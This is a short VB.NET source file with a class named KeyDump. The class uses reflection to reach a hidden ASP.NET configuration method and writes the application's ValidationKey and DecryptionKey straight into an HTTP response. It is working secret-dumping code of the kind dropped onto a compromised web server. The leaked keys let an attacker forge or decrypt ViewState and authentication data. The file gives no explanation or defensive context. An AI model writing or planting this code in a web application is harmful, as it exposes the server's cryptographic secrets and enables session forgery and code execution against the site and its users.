Imports System
Imports System.Reflection
Imports System.Web
Imports System.Web.Configuration

Public Class KeyDump
    Public Shared Sub Dump(ByVal resp As HttpResponse)
        Dim t As Type = GetType(MachineKeySection)
        Dim m As MethodInfo = t.GetMethod("GetApplicationConfig", BindingFlags.Static Or BindingFlags.NonPublic)
        Dim cfg As MachineKeySection = CType(m.Invoke(Nothing, Nothing), MachineKeySection)
        resp.Write(cfg.ValidationKey & ":" & cfg.DecryptionKey)
    End Sub
End Class
